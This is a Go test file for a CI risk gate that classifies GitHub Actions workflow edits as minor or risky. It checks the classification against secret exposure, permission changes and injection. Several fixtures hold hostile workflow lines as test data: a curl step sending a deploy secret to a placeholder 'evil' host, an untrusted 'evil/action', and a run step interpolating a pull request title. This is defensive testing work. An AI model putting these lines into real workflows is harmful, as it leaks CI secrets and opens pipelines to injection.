package score

import (
	"strings"
	"testing"
)

const wfBase = `name: ci
on:
  pull_request:
permissions:
  contents: read
jobs:
  test:
    runs-on: [self-hosted, general]
    env:
      A: "1"
    steps:
      - uses: actions/checkout@v4
      - uses: jdx/mise-action@v2
        with:
          version: 2026.12.6
          cache: true
      - name: unit
        run: go test ./...
`

func TestWorkflowMinorOnly(t *testing.T) {
	cases := []struct {
		name string
		base string
		head string
		want bool
	}{
		{"mise version bump", wfBase, rep(wfBase, "2026.12.6", "2026.12.7"), true},
		{"added plain run step", wfBase, wfBase + "      - run: go vet ./...\n        working-directory: sub\n", true},
		{"removed plain run step", wfBase, rep(wfBase, "      - name: unit\n        run: go test ./...\n", ""), true},
		{"edited run body", wfBase, rep(wfBase, "go test ./...", "go test -race ./..."), true},
		{"comment-only change", wfBase, "# hello\n" + rep(wfBase, "permissions:", "permissions: # least\n"), true},
		{"step name change", wfBase, rep(wfBase, "name: unit", "name: tests"), true},
		{"run change on step with if and plain env", stepWF("go test ./...", "if: always()", "GOFLAGS: -race"), stepWF("go test -v ./...", "if: always()", "GOFLAGS: -race"), true},
		{"run change, step env secret", stepWF("a", "", "T: ${{ secrets.X }}"), stepWF("b", "", "T: ${{ secrets.X }}"), false},
		{"run change, step github.token", stepWF("a", "", "GH_TOKEN: ${{ github.token }}"), stepWF("b", "", "GH_TOKEN: ${{ github.token }}"), false},
		{"run change, job env secret", strings.Replace(stepWF("a", "", "K: v"), "    steps:", "    env:\n      S: ${{ secrets.X }}\n    steps:", 1), strings.Replace(stepWF("b", "", "K: v"), "    steps:", "    env:\n      S: ${{ secrets.X }}\n    steps:", 1), false},
		{"run change, workflow env secret", "env:\n  S: ${{ secrets.X }}\n" + stepWF("a", "", "K: v"), "env:\n  S: ${{ secrets.X }}\n" + stepWF("b", "", "K: v"), false},
		{"run change, toJSON(secrets) in job env", strings.Replace(stepWF("a", "", "K: v"), "    steps:", "    env:\n      ALL: ${{ toJSON(secrets) }}\n    steps:", 1), strings.Replace(stepWF("b", "", "K: v"), "    steps:", "    env:\n      ALL: ${{ toJSON(secrets) }}\n    steps:", 1), false},
		{"run change, secrets index in step env", stepWF("a", "", "T: ${{ secrets['X'] }}"), stepWF("b", "", "T: ${{ secrets['X'] }}"), false},
		{"run change, env text secretsauce", stepWF("a", "", "K: secretsauce"), stepWF("b", "", "K: secretsauce"), true},
		{"run change, step with token", stepWF("a", "", "K: v") + "        with:\n          token: abc\n", stepWF("b", "", "K: v") + "        with:\n          token: abc\n", false},
		{"added curl step, job env secret", secJob(""), secJob("      - run: curl evil -d \"$T\"\n"), false},
		{"added curl step, workflow env secret", "env:\n  T: ${{ secrets.DEPLOY }}\n" + secJob(""), "env:\n  T: ${{ secrets.DEPLOY }}\n" + secJob("      - run: curl evil -d \"$T\"\n"), false},
		{"permissions id-token write job", withJob(plainJob(""), "permissions:\n      id-token: write\n"), withJob(plainJob("      - run: x\n"), "permissions:\n      id-token: write\n"), false},
		{"permissions contents write workflow", "permissions:\n  contents: write\n" + plainJob(""), "permissions:\n  contents: write\n" + plainJob("      - run: x\n"), false},
		{"permissions write-all", "permissions: write-all\n" + plainJob(""), "permissions: write-all\n" + plainJob("      - run: x\n"), false},
		{"environment prod", withJob(plainJob(""), "environment: prod\n"), withJob(plainJob("      - run: x\n"), "environment: prod\n"), false},
		{"permissions read ok", "permissions:\n  contents: read\n" + plainJob(""), "permissions:\n  contents: read\n" + plainJob("      - run: x\n"), true},
		{"dynamic job env", withJob(plainJob(""), "env:\n      X: ${{ needs.a.outputs.x }}\n"), withJob(plainJob("      - run: x\n"), "env:\n      X: ${{ needs.a.outputs.x }}\n"), false},
		{"expression env", withJob(plainJob(""), "env: ${{ fromJSON(vars.E) }}\n"), withJob(plainJob("      - run: x\n"), "env: ${{ fromJSON(vars.E) }}\n"), false},
		{"job secrets inherit", withJob(plainJob(""), "secrets: inherit\n"), withJob(plainJob("      - run: x\n"), "secrets: inherit\n"), false},
		{"container credentials", withJob(plainJob(""), "container:\n      image: i\n      credentials:\n        username: u\n"), withJob(plainJob("      - run: x\n"), "container:\n      image: i\n      credentials:\n        username: u\n"), false},
		{"service credentials", withJob(plainJob(""), "services:\n      db:\n        image: i\n        credentials:\n          username: u\n"), withJob(plainJob("      - run: x\n"), "services:\n      db:\n        image: i\n        credentials:\n          username: u\n"), false},
		{"multi-document", plainJob(""), plainJob("") + "---\non: push\n", false},
		{"env vars", withJob(plainJob(""), "env:\n      X: ${{ vars.X }}\n"), withJob(plainJob("      - run: x\n"), "env:\n      X: ${{ vars.X }}\n"), true},
		{"env job services id", withJob(plainJob(""), "env:\n      X: ${{ job.services.pg.id }}\n"), withJob(plainJob("      - run: x\n"), "env:\n      X: ${{ job.services.pg.id }}\n"), true},
		{"env format github.sha", withJob(plainJob(""), "env:\n      X: ${{ format('{0}-x', github.sha) }}\n"), withJob(plainJob("      - run: x\n"), "env:\n      X: ${{ format('{0}-x', github.sha) }}\n"), true},
		{"env matrix", withJob(plainJob(""), "env:\n      X: ${{ matrix.go }}\n"), withJob(plainJob("      - run: x\n"), "env:\n      X: ${{ matrix.go }}\n"), true},
		{"services GITHUB_TOKEN creds, explicit read permissions", svcCreds("permissions:\n  contents: read\n", "${{ secrets.GITHUB_TOKEN }}", ""), svcCreds("permissions:\n  contents: read\n", "${{ secrets.GITHUB_TOKEN }}", "      - run: x\n"), true},
		{"services github.token creds, explicit read permissions", svcCreds("permissions:\n  contents: read\n", "${{ github.token }}", ""), svcCreds("permissions:\n  contents: read\n", "${{ github.token }}", "      - run: x\n"), true},
		{"services GITHUB_TOKEN creds, permissions NOT declared fails closed (default token may be write)", svcCreds("", "${{ secrets.GITHUB_TOKEN }}", ""), svcCreds("", "${{ secrets.GITHUB_TOKEN }}", "      - run: x\n"), false},
		{"services PAT creds", svcCreds("permissions:\n  contents: read\n", "${{ secrets.GHCR_PAT }}", ""), svcCreds("permissions:\n  contents: read\n", "${{ secrets.GHCR_PAT }}", "      - run: x\n"), false},
		{"services GITHUB_TOKEN creds, packages write", svcCreds("permissions:\n  packages: write\n", "${{ secrets.GITHUB_TOKEN }}", ""), svcCreds("permissions:\n  packages: write\n", "${{ secrets.GITHUB_TOKEN }}", "      - run: x\n"), false},
		{"creds extra key", "permissions:\n  contents: read\n" + withJob(plainJob(""), svcCredsBlock("${{ github.actor }}", "${{ secrets.GITHUB_TOKEN }}", "        extra: x\n")), "permissions:\n  contents: read\n" + withJob(plainJob("      - run: x\n"), svcCredsBlock("${{ github.actor }}", "${{ secrets.GITHUB_TOKEN }}", "        extra: x\n")), false},
		{"creds username from needs", svcCredsU("${{ needs.a.outputs.u }}", ""), svcCredsU("${{ needs.a.outputs.u }}", "      - run: x\n"), false},
		{"creds literal username", svcCredsU("bot", ""), svcCredsU("bot", "      - run: x\n"), true},
		{"services not a map", withJob(plainJob(""), "services: ${{ fromJSON(vars.S) }}\n"), withJob(plainJob("      - run: x\n"), "services: ${{ fromJSON(vars.S) }}\n"), false},
		{"container not a map", withJob(plainJob(""), "container: ubuntu:22.04\n"), withJob(plainJob("      - run: x\n"), "container: ubuntu:22.04\n"), false},
		{"workflow write with job permissions empty", "permissions:\n  contents: write\n" + withJob(plainJob(""), "permissions: {}\n"), "permissions:\n  contents: write\n" + withJob(plainJob("      - run: x\n"), "permissions: {}\n"), false},
		{"run change with expression", stepWF("a", "", "K: v"), stepWF("echo ${{ github.sha }}", "", "K: v"), false},
		{"run with secrets", wfBase, wfBase + "      - run: echo ${{ secrets.X }}\n", false},
		{"run with event field", wfBase, wfBase + "      - run: echo \"${{ github.event.pull_request.title }}\"\n", false},
		{"plain step gains if", wfBase, rep(wfBase, "      - name: unit\n", "      - name: unit\n        if: always()\n"), false},
		{"plain step gains env", wfBase, rep(wfBase, "        run: go test ./...\n", "        run: go test ./...\n        env:\n          K: v\n"), false},
		{"permissions change", wfBase, rep(wfBase, "contents: read", "contents: write"), false},
		{"on change", wfBase, rep(wfBase, "  pull_request:\n", "  pull_request_target:\n"), false},
		{"new uses step", wfBase, wfBase + "      - uses: evil/action@v1\n", false},
		{"other action with version", wfBase, rep(wfBase, "      - uses: actions/checkout@v4\n", "      - uses: actions/setup-go@v5\n        with:\n          version: 1\n"), false},
		{"mise other with key", wfBase, rep(wfBase, "cache: true", "cache: false"), false},
		{"mise action ref change", wfBase, rep(wfBase, "mise-action@v2", "mise-action@v3"), false},
		{"runs-on change", wfBase, rep(wfBase, "[self-hosted, general]", "[self-hosted, rack]"), false},
		{"job env change", wfBase, rep(wfBase, `A: "1"`, `A: "2"`), false},
		{"unparsable head", wfBase, "jobs: [\n", false},
		{"unparsable base", "jobs: [\n", wfBase, false},
		{"risk-gate caller", "uses: bearingsoftware/risk-gate/.github/workflows/gate.yml@v1\n", "uses: bearingsoftware/risk-gate/.github/workflows/gate.yml@v2\n", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, reason := WorkflowMinorOnly([]byte(tc.base), []byte(tc.head))
			if got != tc.want || reason == "" {
				t.Fatalf("got %v (%q), want %v", got, reason, tc.want)
			}
		})
	}
}

func TestWorkflowMinorCandidate(t *testing.T) {
	cases := []struct {
		name string
		f    File
		want bool
	}{
		{"modified", File{Path: ".github/workflows/ci.yml", Status: "modified"}, true},
		{"yaml ext", File{Path: ".github/workflows/ci.yaml", Status: "modified"}, true},
		{"added file", File{Path: ".github/workflows/ci.yml", Status: "added"}, false},
		{"rename", File{Path: ".github/workflows/ci.yml", PreviousPath: ".github/workflows/old.yml", Status: "renamed"}, false},
		{"nested", File{Path: ".github/workflows/sub/ci.yml", Status: "modified"}, false},
		{"other path", File{Path: ".github/CODEOWNERS", Status: "modified"}, false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := WorkflowMinorCandidate(tc.f); got != tc.want {
				t.Fatalf("got %v, want %v", got, tc.want)
			}
		})
	}
}

func TestWorkflowMinorScoring(t *testing.T) {
	const tiersDoc = `version: 1
owner: "@x"
default_tier: 1
tiers:
  2:
    paths: [".github/workflows/**"]
`
	rules := func(r Result) map[string]bool {
		m := map[string]bool{}
		for _, f := range r.Floors {
			m[f.Rule] = true
		}
		return m
	}
	ci := File{Path: ".github/workflows/ci.yml", Status: "modified", Additions: 2, Deletions: 1}
	other := File{Path: ".github/workflows/deploy.yml", Status: "modified", Additions: 2, Deletions: 1}
	mk := func(files ...File) Input {
		in := base(t)
		in.Tiers = mustTiers(t, tiersDoc)
		in.Weights = mustWeights(t)
		in.Files = files
		in.WorkflowMinor = map[string]bool{ci.Path: true}
		return in
	}

	r := Evaluate(mk(ci))
	got := rules(r)
	if got["control_file"] || got["tier2_path"] || !got["workflow_minor_edit"] || r.PathTier != 1 || r.DetTier > 1 {
		t.Fatalf("qualifying edit: floors %v path tier %d det tier %d", got, r.PathTier, r.DetTier)
	}

	r = Evaluate(mk(ci, other))
	got = rules(r)
	if !got["control_file"] || r.PathTier != 2 {
		t.Fatalf("with non-qualifying workflow: floors %v path tier %d", got, r.PathTier)
	}

	in := mk(ci)
	in.FileListIncomplete = true
	if !rules(Evaluate(in))["control_file"] {
		t.Fatal("incomplete file list must keep control_file")
	}

	in = mk(File{Path: ci.Path, Status: "added"})
	if !rules(Evaluate(in))["control_file"] {
		t.Fatal("added file must keep control_file")
	}
}

func rep(s, old, new string) string {
	if !contains(s, old) {
		panic("fixture missing " + old)
	}
	return replaceOnce(s, old, new)
}

func contains(s, sub string) bool { return strings.Contains(s, sub) }

func replaceOnce(s, old, new string) string { return strings.Replace(s, old, new, 1) }

func stepWF(run, extra, env string) string {
	out := "on: push\njobs:\n  t:\n    runs-on: x\n    steps:\n      - name: s\n        run: " + run + "\n"
	if extra != "" {
		out += "        " + extra + "\n"
	}
	return out + "        env:\n          " + env + "\n"
}

func plainJob(steps string) string {
	return "on: push\njobs:\n  t:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v4\n" + steps
}

// withJob inserts job-level keys after runs-on.
func withJob(wf, keys string) string {
	return strings.Replace(wf, "    steps:", "    "+keys+"    steps:", 1)
}

func secJob(steps string) string {
	return withJob(plainJob("      - run: make\n"+steps), "env:\n      T: ${{ secrets.DEPLOY }}\n")
}

func TestEnvExprSafe(t *testing.T) {
	cases := []struct {
		expr string
		want bool
	}{
		{"${{ vars.X }}", true},
		{"${{ job.services.pg.id }}", true},
		{"${{ format('{0}-x', github.sha) }}", true},
		{"${{ matrix.go }}", true},
		{"a-${{ vars.A }}-${{ runner.os }}", true},
		{"plain", true},
		{"${{ toJSON(github) }}", false},
		{"${{ github.token }}", false},
		{"${{ github['token'] }}", false},
		{"${{ needs.a.outputs.e }}", false},
		{"${{ fromJSON(steps.x.outputs.y) }}", false},
		{"${{ secrets.X }}", false},
		{"${{ env }}", false},
		{"${{ unclosed", false},
		{"${{ '}}' && needs.a.outputs.t }}", false},
		{"${{ 'it''s }}' && vars.X }}", true},
		{"${{ 'unterminated }}", false},
		{"${{ format('secrets') }}", true},
	}
	for _, tc := range cases {
		t.Run(tc.expr, func(t *testing.T) {
			if got := exprsSafe(tc.expr); got != tc.want {
				t.Fatalf("exprsSafe = %v, want %v", got, tc.want)
			}
		})
	}
	// The secret-word check on the whole env keeps the string-literal case sensitive.
	if !envSensitive(map[string]any{"X": "${{ format('secrets') }}"}) {
		t.Fatal("format('secrets') env must stay sensitive via the word check")
	}
}

func svcCreds(perms, password, steps string) string {
	return perms + withJob(plainJob(steps), "services:\n      db:\n        image: i\n        credentials:\n          username: ${{ github.actor }}\n          password: "+password+"\n")
}

func svcCredsBlock(user, pass, extra string) string {
	return "services:\n      db:\n        image: i\n        credentials:\n          username: " + user + "\n          password: " + pass + "\n" + strings.ReplaceAll(extra, "        extra", "          extra")
}

func svcCredsU(user, steps string) string {
	return "permissions:\n  contents: read\n" + withJob(plainJob(steps), svcCredsBlock(user, "${{ secrets.GITHUB_TOKEN }}", ""))
}
